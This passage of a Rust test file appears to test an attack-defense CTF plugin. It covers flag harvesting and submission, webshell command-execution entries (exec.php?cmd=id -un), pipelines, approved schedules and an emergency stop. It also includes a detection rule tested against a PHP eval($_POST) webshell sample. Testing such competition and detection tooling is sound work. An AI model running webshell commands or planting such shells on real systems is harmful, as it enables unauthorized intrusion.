        &format!(
            r#"{{"action":"capture_confirm","capture_id":"{cap_id}","url":"http://10.0.0.9/drop.php","method":"post"}}"#
        ),
    );
    assert_eq!(v["confirmed"], true);
    assert_eq!(v["capture_id"].as_str().unwrap(), cap_id);
    let conf_ent = v["entry"]["entry_id"].as_str().unwrap().to_string();
    assert_eq!(v["entry"]["origin"], "capture");
    assert_eq!(v["entry"]["origin_ref"].as_str().unwrap(), cap_id);
    assert_eq!(v["entry"]["title"], "审计_日志.txt", "title 缺省 = 缴获名");
    assert_eq!(v["entry"]["method"], "POST");
    let v = ok(&st, r#"{"action":"capture_list"}"#);
    assert_eq!(v["items"][0]["status"], "confirmed", "缴获转 confirmed");
    assert_eq!(
        v["items"][0]["confirmed_entry_id"].as_str().unwrap(),
        conf_ent,
        "回填确认入口 id"
    );
    assert!(
        err(
            &st,
            &format!(
                r#"{{"action":"capture_confirm","capture_id":"{cap_id}","url":"http://10.0.0.9/x.php"}}"#
            )
        )
        .contains("一缴获一入口"),
        "重复确认拒"
    );
    let v = ok(&st, r#"{"action":"entry_list","kind":"entry"}"#);
    assert!(
        v["items"]
            .as_array()
            .unwrap()
            .iter()
            .any(|e| e["entry_id"].as_str() == Some(conf_ent.as_str())),
        "确认后的入口进清单"
    );
}

// ---------------------------------------------------------------------------
// 批次 D 子动作面（收割台账 + 提交通道 + 规则面工具臂）
// ---------------------------------------------------------------------------

/// 多连发 loopback 端点：accept `accepts` 个连接，每单收齐请求串（含 body）
/// 后回固定响应；join 收回全部请求串（顺序 = 连接顺序）。
fn spawn_submit_endpoint(
    accepts: usize,
    response: &'static str,
) -> (String, std::thread::JoinHandle<Vec<String>>) {
    use std::io::{Read, Write};
    let listener = std::net::TcpListener::bind("127.0.0.1:0").expect("loopback bind 失败");
    let addr = listener.local_addr().expect("local_addr 失败");
    let handle = std::thread::spawn(move || {
        let mut captured = Vec::new();
        while captured.len() < accepts {
            let (mut sock, _) = match listener.accept() {
                Ok(v) => v,
                Err(_) => break,
            };
            let _ = sock.set_read_timeout(Some(Duration::from_secs(10)));
            let mut buf = Vec::new();
            let mut tmp = [0u8; 4096];
            loop {
                let hend = buf.windows(4).position(|w| w == b"\r\n\r\n");
                let body_needed = match hend {
                    None => None,
                    Some(h) => {
                        let head = String::from_utf8_lossy(&buf[..h]).to_ascii_lowercase();
                        Some(
                            head.lines()
                                .find_map(|l| l.strip_prefix("content-length:"))
                                .and_then(|v| v.trim().parse::<usize>().ok())
                                .unwrap_or(0),
                        )
                    }
                };
                if let (Some(h), Some(need)) = (hend, body_needed)
                    && buf.len() - h - 4 >= need
                {
                    break;
                }
                let n = sock.read(&mut tmp).unwrap_or(0);
                if n == 0 {
                    break;
                }
                buf.extend_from_slice(&tmp[..n]);
            }
            let _ = sock.write_all(response.as_bytes());
            let _ = sock.flush();
            captured.push(String::from_utf8_lossy(&buf).to_string());
        }
        captured
    });
    (format!("http://{addr}/submit?flag={{flag}}"), handle)
}

/// flag_backfill 人工回填臂：状态词表域检 + 未知条目诚实拒 + accepted 回填
/// （note 留痕）+ 台账计数翻账 + submitted→pending 拨回（回填注释钦定的
/// 重提前置场景；注记缺席 = 保留原注记）。
#[test]
fn flag_backfill_verdict_ledger() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop.clone());

    let r = call_tool(&st, r#"{"action":"flag_add","content":"NB{gc_test}"}"#);
    assert!(!r.is_error, "{}", r.content);
    let f: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    let fid = f["flag"]["flag_id"].as_str().unwrap().to_string();

    // 域检：未知条目 / 非法状态 诚实拒。
    let r = call_tool(
        &st,
        r#"{"action":"flag_backfill","flag_id":"flg-nosuch","state":"accepted"}"#,
    );
    assert!(r.is_error && r.content.contains("得分物不存在"));
    let r = call_tool(
        &st,
        &format!(r#"{{"action":"flag_backfill","flag_id":"{fid}","state":"won"}}"#),
    );
    assert!(r.is_error && r.content.contains("state 必须是台账词表"));

    // accepted 回填：state 翻转 + note 留痕（回执证据 → 台账裁定）。
    let r = call_tool(
        &st,
        &format!(
            r#"{{"action":"flag_backfill","flag_id":"{fid}","state":"accepted","note":"platform accepted score=100"}}"#
        ),
    );
    assert!(!r.is_error, "{}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["backfilled"], true);
    assert_eq!(v["flag"]["state"], "accepted");
    assert_eq!(v["flag"]["note"], "platform accepted score=100");

    // 台账翻账：accepted=1。
    let r = call_tool(&st, r#"{"action":"flag_list"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["counts"]["accepted"], 1);

    // 拨回 pending（重提前置）：注记缺席 = 保留原注记。
    let r = call_tool(
        &st,
        &format!(r#"{{"action":"flag_backfill","flag_id":"{fid}","state":"pending"}}"#),
    );
    assert!(!r.is_error, "{}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["flag"]["state"], "pending");
    assert_eq!(
        v["flag"]["note"], "platform accepted score=100",
        "注记缺席 = 保留原注记"
    );
}

/// 批次 D 工具臂全链：flag_add/list/submit 经真 loopback 端点走 dispatch
/// 全链；channel_test 金丝雀真发一单；estop 在分发入口罩下全部写面/网络
/// 面子动作；句柄层类型域检（flag_ids 数组 / selfcheck_submit 布尔 /
/// timeout_secs 整数）在 handler 拒。
#[test]
fn flag_channel_subactions_end_to_end() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop.clone());

    // 句柄层类型域检（handler 拒——文案钉死，不到引擎）。
    let r = call_tool(&st, r#"{"action":"flag_submit","flag_ids":"a"}"#);
    assert!(r.is_error && r.content.contains("flag_ids 必须是字符串数组"));
    let r = call_tool(&st, r#"{"action":"flag_submit","flag_ids":["a",5]}"#);
    assert!(r.is_error && r.content.contains("flag_ids 元素必须是字符串"));
    let r = call_tool(
        &st,
        r#"{"action":"channel_set","url":"http://127.0.0.1:1/","selfcheck_submit":"yes"}"#,
    );
    assert!(r.is_error && r.content.contains("selfcheck_submit 必须是布尔"));
    let r = call_tool(
        &st,
        r#"{"action":"channel_set","url":"http://127.0.0.1:1/","timeout_secs":"15"}"#,
    );
    assert!(r.is_error && r.content.contains("timeout_secs 必须是非负整数"));

    // 通道未配置 → 提交诚实拒；channel_get = 未配置档；url/body 全无
    // {flag} 占位符 → 配置面 loud 拦。
    let r = call_tool(&st, r#"{"action":"flag_submit"}"#);
    assert!(r.is_error && r.content.contains("提交通道未配置"));
    let r = call_tool(&st, r#"{"action":"channel_get"}"#);
    assert!(!r.is_error);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["channel"]["configured"], false);
    let r = call_tool(
        &st,
        r#"{"action":"channel_set","url":"http://127.0.0.1:1/submit"}"#,
    );
    assert!(r.is_error && r.content.contains("{flag} 占位符"));

    // 建目标 + 收割登记：本机目标一条 / 同内容去重 / 他目标另立 / 超帽拒。
    let r = call_tool(
        &st,
        r#"{"action":"target_add","name":"web-a","host":"10.0.0.1"}"#,
    );
    assert!(!r.is_error, "{}", r.content);
    let t: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    let tid = t["target"]["target_id"].as_str().unwrap().to_string();
    let r = call_tool(
        &st,
        r#"{"action":"flag_add","content":"flag{a1b2c3}","round":"r1"}"#,
    );
    assert!(!r.is_error, "{}", r.content);
    let f1: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    let flg1 = f1["flag"]["flag_id"].as_str().unwrap().to_string();
    assert_eq!(f1["flag"]["state"], "pending");
    let r = call_tool(&st, r#"{"action":"flag_add","content":"flag{a1b2c3}"}"#);
    assert!(r.is_error && r.content.contains("重复收割"));
    let r = call_tool(
        &st,
        &format!(r#"{{"action":"flag_add","target_id":"{tid}","content":"flag{{d4e5f6}}"}}"#),
    );
    assert!(!r.is_error, "{}", r.content);
    let f2: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    let _flg2 = f2["flag"]["flag_id"].as_str().unwrap().to_string();
    let big = "f".repeat(crate::model::FLAG_CONTENT_CHARS_CAP + 1);
    let r = call_tool(
        &st,
        &format!(r#"{{"action":"flag_add","content":"{big}"}}"#),
    );
    assert!(r.is_error && r.content.contains("content 超帽"));

    // 台账：计数汇总 + 按目标过滤。
    let r = call_tool(&st, r#"{"action":"flag_list"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["counts"]["pending"], 2);
    assert_eq!(v["flags"].as_array().unwrap().len(), 2);
    let r = call_tool(
        &st,
        &format!(r#"{{"action":"flag_list","target_id":"{tid}"}}"#),
    );
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["flags"].as_array().unwrap().len(), 1);
    assert_eq!(v["flags"][0]["target_id"], tid.as_str());

    // 端点两单预算：默认批提交 1 单 + channel_test 金丝雀 1 单。
    let (url, server) = spawn_submit_endpoint(
        2,
        "HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok",
    );
    let r = call_tool(
        &st,
        &format!(
            r#"{{"action":"channel_set","url":"{url}","method":"post","headers":{{"X-Team":"t1"}},"body":"flag={{flag}}","timeout_secs":5}}"#
        ),
    );
    assert!(!r.is_error, "{}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["saved"], true);
    let r = call_tool(&st, r#"{"action":"channel_get"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["channel"]["configured"], true);
    assert_eq!(v["channel"]["method"], "POST");
    assert_eq!(v["channel"]["effective_timeout_secs"], 5);

    // estop 罩在分发入口：提交与自检金丝雀（真网络动作）全部冻结拒绝。
    estop.store(true, Ordering::SeqCst);
    let r = call_tool(&st, r#"{"action":"flag_submit"}"#);
    assert!(r.is_error && r.content.contains("急停冻结"));
    let r = call_tool(&st, r#"{"action":"channel_test"}"#);
    assert!(r.is_error && r.content.contains("急停冻结"));
    estop.store(false, Ordering::SeqCst);

    // 默认批提交（pending 一键）：本机目标 1 单真发。
    let r = call_tool(&st, r#"{"action":"flag_submit"}"#);
    assert!(!r.is_error, "{}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["submitted"], 1);
    assert_eq!(v["failed"], 0);
    assert_eq!(v["parked"], false);
    assert_eq!(v["items"][0]["flag_id"], flg1.as_str());
    assert_eq!(v["items"][0]["state"], "submitted");
    assert_eq!(v["items"][0]["resp_body"], "ok", "平台回执预览随单返回");

    // 台账翻账：submitted=1（本机）+ pending=1（web-a 未带）。
    let r = call_tool(&st, r#"{"action":"flag_list"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["counts"]["submitted"], 1);
    assert_eq!(v["counts"]["pending"], 1);

    // 已收单不重复：默认批再提交 = 无可提交（零网络——端点已收完两单预算
    // 中的第一单，此步不发连接）。
    let r = call_tool(&st, r#"{"action":"flag_submit"}"#);
    assert!(!r.is_error, "{}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["submitted"], 0);
    assert!(v["note"].as_str().unwrap().contains("无可提交"));

    // 金丝雀自检：真发第二单，台账不动。
    let r = call_tool(&st, r#"{"action":"channel_test"}"#);
    assert!(!r.is_error, "{}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["tested"], true);
    assert_eq!(v["report"]["ok"], true);
    let r = call_tool(&st, r#"{"action":"flag_list"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["counts"]["submitted"], 1, "金丝雀不碰台账");
    assert_eq!(v["counts"]["pending"], 1);

    // 收端点两单：第 1 单 = 提交（占位符渲染 + 自定义头）；第 2 单 = 金丝雀。
    let captured = server.join().expect("端点线程收尾失败");
    assert_eq!(captured.len(), 2, "提交 1 单 + 金丝雀 1 单");
    assert!(
        captured[0].starts_with("POST /submit?flag="),
        "{}",
        captured[0]
    );
    assert!(captured[0].contains("a1b2c3"), "{}", captured[0]);
    assert!(
        captured[0].contains("flag=flag{a1b2c3}"),
        "body 字面渲染: {}",
        captured[0]
    );
    assert!(captured[0].contains("x-team: t1"), "{}", captured[0]);
    assert!(
        captured[1].contains("GOUCHEN_SELFCHECK_"),
        "金丝雀标记: {}",
        captured[1]
    );

    // 规则面二臂：rule_test（草案三型命中 + 证据）与 rule_stats（议题聚合）。
    let draft = serde_json::json!({
        "rule_version": 1,
        "rules": [
            {"id": "d-lit", "layer": "strong", "suggestion": "probe",
             "match": {"kind": "content_literal", "value": "eval($_POST"}},
            {"id": "d-noop", "layer": "obfuscation", "suggestion": "track",
             "match": {"kind": "content_literal", "value": "不存在串"}}
        ]
    })
    .to_string();
    let r = call_tool(
        &st,
        &format!(
            r#"{{"action":"rule_test","rules_json":{},"sample":"<?php eval($_POST['x']); ?>"}}"#,
            serde_json::to_string(&draft).unwrap()
        ),
    );
    assert!(!r.is_error, "{}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["source"], "draft");
    assert_eq!(v["hit_count"], 1);
    assert_eq!(v["hits"][0]["rule_id"], "d-lit");
    assert_eq!(v["hits"][0]["evidence"]["line"], 1);
    let r = call_tool(&st, r#"{"action":"rule_test","sample":"nothing here"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["source"], "current", "草案缺席 = 当前合并集");
    let r = call_tool(&st, r#"{"action":"rule_stats"}"#);
    assert!(!r.is_error, "{}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert!(v["total_issues"].is_u64(), "{}", r.content);
    assert!(v["rules"].is_array());
    assert!(v["ruleset_fingerprint"].is_string());
}

// ---------------------------------------------------------------------------
// 批次三 A：执行通道 + 动作数据面（分发级全链）
// ---------------------------------------------------------------------------

/// 分发级全链：entry_add 带 exec 声明 → entry_exec 真实 loopback HTTP
/// （query percent-encode + marker 切取）→ entry_update exec 三态在清单
/// 投影（has_exec）→ actions 目录坏包诚实列（act_list errors）/ 好包可查
/// （act_get）→ act_run 真实 request 步 + expect 判定 + 运行史三读
/// （run / runs / run_get）。
#[test]
fn dispatch_entry_exec_and_action_surface_end_to_end() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop);
    let ok = |st: &PluginState, args: &str| -> serde_json::Value {
        let r = call_tool(st, args);
        assert!(!r.is_error, "args={args} 应成功: {}", r.content);
        serde_json::from_str(&r.content).unwrap_or_else(|e| panic!("payload 不可解: {e}"))
    };
    let err = |st: &PluginState, args: &str| -> String {
        let r = call_tool(st, args);
        assert!(r.is_error, "args={args} 应被拒绝: {}", r.content);
        r.content
    };

    // 两个 loopback 端点：一个给 entry_exec（query 形态），一个给动作
    // request 步（直接打点）。
    let (url1, h1) =
        spawn_capture_endpoint("HTTP/1.1 200 OK\r\nContent-Length: 16\r\n\r\nuid=0 OUT:gc:END");
    let (url2, h2) =
        spawn_capture_endpoint("HTTP/1.1 200 OK\r\nContent-Length: 11\r\n\r\nuid=0 gid=0");

    // 目标 + 带 exec 声明的入口。
    let v = ok(
        &st,
        r#"{"action":"target_add","name":"host-a","host":"10.0.0.7"}"#,
    );
    let tid = v["target"]["target_id"]
        .as_str()
        .expect("target_id 在场")
        .to_string();
    let exec_decl = serde_json::json!({
        "param": "cmd", "place": "query", "encode": "raw",
        "out_prefix": "OUT:", "out_suffix": ":END"
    })
    .to_string();
    let v = ok(
        &st,
        &format!(
            r#"{{"action":"entry_add","target_id":"{tid}","kind":"entry","title":"shell1","url":"{url1}exec.php","exec":{exec_decl}}}"#
        ),
    );
    assert_eq!(
        v["entry"]["has_exec"], true,
        "带 exec 声明的入口清单投影 has_exec=true"
    );
    let eid = v["entry"]["entry_id"]
        .as_str()
        .expect("entry_id 在场")
        .to_string();

    // 单发执行：query 形态 percent-encode + marker 切取。
    let v = ok(
        &st,
        &format!(r#"{{"action":"entry_exec","entry_id":"{eid}","cmd":"id -un"}}"#),
    );
    assert_eq!(v["output"], "gc", "marker 切取输出: {}", v);
    assert_eq!(v["code"], 200);
    let captured = h1.join().expect("端点线程收尾");
    assert!(
        captured.contains("GET /exec.php?cmd=id%20-un"),
        "query 形态 percent-encode: {captured}"
    );

    // 未声明执行通道的入口：诚实拒绝（错误自带修复路径）。
    let v = ok(
        &st,
        &format!(
            r#"{{"action":"entry_add","target_id":"{tid}","kind":"entry","title":"plain","url":"{url2}plain.php"}}"#
        ),
    );
    let eid_plain = v["entry"]["entry_id"]
        .as_str()
        .expect("entry_id 在场")
        .to_string();
    let e = err(
        &st,
        &format!(r#"{{"action":"entry_exec","entry_id":"{eid_plain}","cmd":"id"}}"#),
    );
    assert!(e.contains("未声明执行通道"), "got: {e}");

    // entry_update exec 三态在分发面：null 清除 → has_exec=false；对象回设
    // → has_exec=true。
    let _ = ok(
        &st,
        &format!(r#"{{"action":"entry_update","entry_id":"{eid}","exec":null}}"#),
    );
    let v = ok(
        &st,
        &format!(r#"{{"action":"entry_list","target_id":"{tid}"}}"#),
    );
    let row = v["items"]
        .as_array()
        .expect("items 数组")
        .iter()
        .find(|e| e["entry_id"] == serde_json::json!(eid))
        .expect("入口行在场")
        .clone();
    assert_eq!(row["has_exec"], false, "exec=null 清除后 has_exec=false");
    let _ = ok(
        &st,
        &format!(r#"{{"action":"entry_update","entry_id":"{eid}","exec":{exec_decl}}}"#),
    );
    let v = ok(
        &st,
        &format!(r#"{{"action":"entry_list","target_id":"{tid}"}}"#),
    );
    let row = v["items"]
        .as_array()
        .expect("items 数组")
        .iter()
        .find(|e| e["entry_id"] == serde_json::json!(eid))
        .expect("入口行在场")
        .clone();
    assert_eq!(row["has_exec"], true, "exec 回设后 has_exec=true");

    // 动作数据面：坏包诚实列 + 好包可查 + 未知动作诚实拒。
    let actions_dir = env.config_dir.join("actions");
    std::fs::create_dir_all(&actions_dir).unwrap();
    std::fs::write(actions_dir.join("act-bad.json"), "{broken json").unwrap();
    let smoke = serde_json::json!({
        "schema_version": 1,
        "action_id": "smoke-request",
        "title": "烟囱动作",
        "category": "custom",
        "risk": "medium",
        "steps": [{
            "step_id": "s1", "title": "打点", "kind": "request",
            "args": {"url": format!("{url2}ping"), "method": "GET"},
            "on_fail": "continue",
            "expect": {"output_contains": ["uid=0"]}
        }]
    });
    std::fs::write(actions_dir.join("smoke-request.json"), smoke.to_string()).unwrap();
    let v = ok(&st, r#"{"action":"act_list"}"#);
    assert_eq!(v["count"], 1, "坏包不进清单: {}", v);
    assert_eq!(v["errors"][0]["file"], "act-bad.json", "坏包诚实列: {}", v);
    let v = ok(&st, r#"{"action":"act_get","action_id":"smoke-request"}"#);
    assert_eq!(v["steps"].as_array().expect("steps").len(), 1);
    let e = err(&st, r#"{"action":"act_get","action_id":"nope"}"#);
    assert!(e.contains("动作不存在"), "got: {e}");

    // act_run：request 步真发 + expect 命中 + 运行史三读。
    let v = ok(
        &st,
        &format!(r#"{{"action":"act_run","action_id":"smoke-request","target_id":"{tid}"}}"#),
    );
    assert_eq!(v["ok"], true, "运行应成功: {}", v);
    assert_eq!(v["steps"][0]["expect_ok"], true);
    assert_eq!(v["steps"][0]["code"], 200);
    let run_id = v["run_id"].as_str().expect("run_id 在场").to_string();
    let captured2 = h2.join().expect("端点二线程收尾");
    assert!(
        captured2.contains("GET /ping"),
        "request 步真发: {captured2}"
    );

    let v = ok(&st, r#"{"action":"act_runs"}"#);
    assert_eq!(v["count"], 1, "运行史计数: {}", v);
    assert_eq!(v["items"][0]["run_id"], serde_json::json!(run_id));
    let v = ok(
        &st,
        &format!(r#"{{"action":"act_run_get","run_id":"{run_id}"}}"#),
    );
    assert_eq!(v["action_id"], "smoke-request");
    assert_eq!(v["steps"].as_array().expect("steps").len(), 1);
}

/// 流水线子动作分发面端到端：pipe_save（保存即校验非法拒存）→ pipe_list/
/// pipe_get → pipe_run 扇出经工具面（含 script 未接线前置拒）→ pipe_run_get
/// 轮询到终态（写透进度可读）→ pipe_cancel 终态实例诚实拒。
#[test]
fn pipe_surface_dispatch_end_to_end() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop);
    let ok = |st: &PluginState, args: &str| -> serde_json::Value {
        let r = call_tool(st, args);
        assert!(!r.is_error, "args={args} 应成功: {}", r.content);
        serde_json::from_str(&r.content).unwrap_or_else(|e| panic!("payload 不可解: {e}"))
    };
    let err = |st: &PluginState, args: &str| -> String {
        let r = call_tool(st, args);
        assert!(r.is_error, "args={args} 应被拒绝: {}", r.content);
        r.content
    };

    // 目标 + exec 入口（单连接端点——契约只有一步 exec，一次命中）。
    let (url, h) =
        spawn_capture_endpoint("HTTP/1.1 200 OK\r\nContent-Length: 16\r\n\r\nuid=0 OUT:gc:END");
    let v = ok(
        &st,
        r#"{"action":"target_add","name":"host-a","host":"10.0.0.7"}"#,
    );
    let tid = v["target"]["target_id"]
        .as_str()
        .expect("target_id 在场")
        .to_string();
    let exec_decl = serde_json::json!({
        "param": "cmd", "place": "query", "encode": "raw",
        "out_prefix": "OUT:", "out_suffix": ":END"
    })
    .to_string();
    let v = ok(
        &st,
        &format!(
            r#"{{"action":"entry_add","target_id":"{tid}","kind":"entry","title":"shell1","url":"{url}exec.php","exec":{exec_decl}}}"#
        ),
    );
    let eid = v["entry"]["entry_id"]
        .as_str()
        .expect("entry_id 在场")
        .to_string();

    // pipe_save 工具面：坏步型拒存（保存即校验，磁盘无残留）。
    let e = err(
        &st,
        r#"{"action":"pipe_save","pipe":{"schema_version":1,"pipe_id":"p-bad","title":"x","risk":"high","note":"","steps":[{"step_id":"a","title":"a","kind":"weird","args":{}}]}}"#,
    );
    assert!(e.contains("非法步型") || e.contains("kind"), "got: {e}");
    assert!(
        !env.config_dir.join("pipes").join("p-bad.json").exists(),
        "拒存不落盘"
    );

    // 好契约保存 → 清单/详情可查。
    let pipe = serde_json::json!({
        "schema_version": 1, "pipe_id": "p-e2e", "title": "e2e", "risk": "medium", "note": "",
        "steps": [{
            "step_id": "ex", "title": "e", "kind": "exec", "args": {"cmd": "{cmd}"},
            "expect": {"output_contains": ["gc"]}
        }]
    });
    let v = ok(&st, &format!(r#"{{"action":"pipe_save","pipe":{pipe}}}"#));
    assert_eq!(v["saved"], true);
    let v = ok(&st, r#"{"action":"pipe_list"}"#);
    assert_eq!(v["count"], 1, "坏契约拒存后仅 1 份在场: {}", v);
    let v = ok(&st, r#"{"action":"pipe_get","pipe_id":"p-e2e"}"#);
    assert_eq!(v["pipe_id"], "p-e2e");

    // pipe_run 前置闸工具面：script 步已接线（批次 D）——空 args 契约照常
    // 派发、步级诚实失败（缺 payload_id）；未知契约诚实拒。
    // 手写契约文件（不经 pipe_save——绕开校验面直落数据包，引擎加载时校验）。
    let script_dir = env.config_dir.join("pipes");
    std::fs::create_dir_all(&script_dir).unwrap();
    std::fs::write(
        script_dir.join("p-script.json"),
        serde_json::json!({
            "schema_version": 1, "pipe_id": "p-script", "title": "s",
            "risk": "medium", "note": "",
            "steps": [{"step_id": "sc", "title": "s", "kind": "script", "args": {}}]
        })
        .to_string(),
    )
    .unwrap();
    let v = ok(
        &st,
        &format!(
            r#"{{"action":"pipe_run","pipe_id":"p-script","target_ids":["{tid}"],"entry_id":"{eid}"}}"#
        ),
    );
    let script_run_id = v["runs"][0]["run_id"]
        .as_str()
        .expect("script 契约照常派发 run_id 在场")
        .to_string();
    assert!(
        wait_until(
            || {
                let r = call_tool(
                    &st,
                    &format!(r#"{{"action":"pipe_run_get","run_id":"{script_run_id}"}}"#),
                );
                !r.is_error && r.content.contains("\"status\":\"failed\"")
            },
            std::time::Duration::from_secs(10),
        ),
        "script 步缺参应步级失败落 failed 终态",
    );
    let r = call_tool(
        &st,
        &format!(r#"{{"action":"pipe_run_get","run_id":"{script_run_id}"}}"#),
    );
    assert!(
        r.content.contains("payload_id"),
        "步级错误自带缺参名: {}",
        r.content
    );

    // 扇出执行经工具面 → 轮询 pipe_run_get 到终态（写透可读）。
    let v = ok(
        &st,
        &format!(
            r#"{{"action":"pipe_run","pipe_id":"p-e2e","target_ids":["{tid}"],"entry_id":"{eid}","cmd":"id -un"}}"#
        ),
    );
    let run_id = v["runs"][0]["run_id"]
        .as_str()
        .expect("run_id 在场")
        .to_string();
    assert!(
        wait_until(
            || {
                let r = call_tool(
                    &st,
                    &format!(r#"{{"action":"pipe_run_get","run_id":"{run_id}"}}"#),
                );
                !r.is_error
                    && r.content.contains("\"status\":\"")
                    && !r.content.contains("\"status\":\"running\"")
            },
            Duration::from_secs(30),
        ),
        "运行实例 {run_id} 未在时限内离开 running 态"
    );
    let v = ok(
        &st,
        &format!(r#"{{"action":"pipe_run_get","run_id":"{run_id}"}}"#),
    );
    assert_eq!(v["status"], "done", "期望命中 → done: {}", v);
    assert_eq!(v["ok"], true);
    assert_eq!(
        v["steps"][0]["output"], "gc",
        "marker 切取输出进步骤记录: {}",
        v
    );
    assert_eq!(v["steps"][0]["expect_ok"], true);

    // 终态实例 pipe_cancel 诚实拒（不在执行中）。
    let e = err(
        &st,
        &format!(r#"{{"action":"pipe_cancel","run_id":"{run_id}"}}"#),
    );
    assert!(e.contains("不在执行中"), "got: {e}");

    let _ = h.join().expect("端点线程收尾");
}

/// 行动计划/周期调度子动作分发面端到端（批次 C——工具臂契约）：plan_save
/// 凭证字段引擎钉死（入参带 status/approved 也恒 proposed）→ schedule_save
/// 保存即校验（enabled=true / 坏 kind 拒存；缺参与解析失败文案）→ 无批启用
/// 拒臂文案经工具面 → plan_approve（operator 必填）→ 契约缺席启用前置拒 →
/// schedule_get 全量记录 → 启用 → schedule_list 状态段 → schedule_run_now
/// 真扇出到终态（手动发车不占记账）→ 启用中改写/移除诚实拒 → 禁用 →
/// 移除 → 修订接管自动撤旧批 → plan_revoke（reason 必填；终态再撤拒）→
/// 急停罩读面。
#[test]
fn plan_schedule_surface_dispatch_end_to_end() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop);
    let ok = |st: &PluginState, args: &str| -> serde_json::Value {
        let r = call_tool(st, args);
        assert!(!r.is_error, "args={args} 应成功: {}", r.content);
        serde_json::from_str(&r.content).unwrap_or_else(|e| panic!("payload 不可解: {e}"))
    };
    let err = |st: &PluginState, args: &str| -> String {
        let r = call_tool(st, args);
        assert!(r.is_error, "args={args} 应被拒绝: {}", r.content);
        r.content
    };

    // ---- plan_save：凭证字段引擎钉死（提案恒待批）----
    let e = err(&st, r#"{"action":"plan_save"}"#);
    assert!(e.contains("缺少参数 plan"), "got: {e}");
    let e = err(&st, r#"{"action":"plan_save","plan":{"note":"缺 title"}}"#);
    assert!(e.contains("plan 计划 JSON 解析失败"), "got: {e}");
    let e = err(
        &st,
        r#"{"action":"plan_save","plan":{"plan_id":"pl-x","title":""}}"#,
    );
    assert!(e.contains("title 必须非空"), "got: {e}");
    let e = err(
        &st,
        r#"{"action":"plan_save","plan":{"plan_id":"pl-x","title":"坏覆盖项","cover":["含 空格"]}}"#,
    );
    assert!(e.contains("cover 项"), "got: {e}");
    let v = ok(
        &st,
        r#"{"action":"plan_save","plan":{"plan_id":"pl-c","title":"赛点重打","note":"开局 5 分钟一次","cover":["s-c","s-other"],"status":"approved","approved":{"at_ms":1,"operator":"forged"},"revoked":{"reason":"forged"}}}"#,
    );
    assert_eq!(v["saved"], true);
    assert_eq!(v["plan"]["status"], "proposed", "入参凭证态不采信: {v}");
    assert!(v["plan"]["approved"].is_null(), "入参批准留痕不采信: {v}");
    assert!(v["plan"]["revoked"].is_null(), "入参撤销留痕不采信: {v}");
    assert_eq!(v["plan"]["cover"], serde_json::json!(["s-c", "s-other"]));
    // plan_id 缺席自动生成；显式重复诚实拒（修订 = 新计划）。
    let v = ok(
        &st,
        r#"{"action":"plan_save","plan":{"title":"自动号","cover":[]}}"#,
    );
    let auto_id = v["plan"]["plan_id"].as_str().expect("plan_id 在场");
    assert!(auto_id.starts_with("plan-"), "自动号形态: {auto_id}");
    let e = err(
        &st,
        r#"{"action":"plan_save","plan":{"plan_id":"pl-c","title":"重复号"}}"#,
    );
    assert!(e.contains("计划已存在"), "got: {e}");
    let v = ok(&st, r#"{"action":"plan_list"}"#);
    assert_eq!(v["count"], 2, "{v}");
    let v = ok(&st, r#"{"action":"plan_list","status":"approved"}"#);
    assert_eq!(v["count"], 0, "尚无批准计划: {v}");
    let e = err(&st, r#"{"action":"plan_list","status":"weird"}"#);
    assert!(e.contains("status 过滤值非法"), "got: {e}");

    // ---- schedule_save：保存即校验非法拒存 ----
    let e = err(&st, r#"{"action":"schedule_save"}"#);
    assert!(e.contains("缺少参数 schedule"), "got: {e}");
    let e = err(
        &st,
        r#"{"action":"schedule_save","schedule":{"sched_id":"s-c","title":"缺 kind"}}"#,
    );
    assert!(e.contains("schedule 调度 JSON 解析失败"), "got: {e}");
    let e = err(
        &st,
        r#"{"action":"schedule_save","schedule":{"sched_id":"s-c","title":"坏触发型","kind":"weird","plan_id":"pl-c","pipe_id":"p-c","target_ids":["t-x"]}}"#,
    );
    assert!(e.contains("kind 必须是"), "got: {e}");
    let e = err(
        &st,
        r#"{"action":"schedule_save","schedule":{"sched_id":"s-c","title":"风暴配置","kind":"interval","interval_secs":5,"plan_id":"pl-c","pipe_id":"p-c","target_ids":["t-x"]}}"#,
    );
    assert!(e.contains("interval_secs 越域"), "got: {e}");
    let e = err(
        &st,
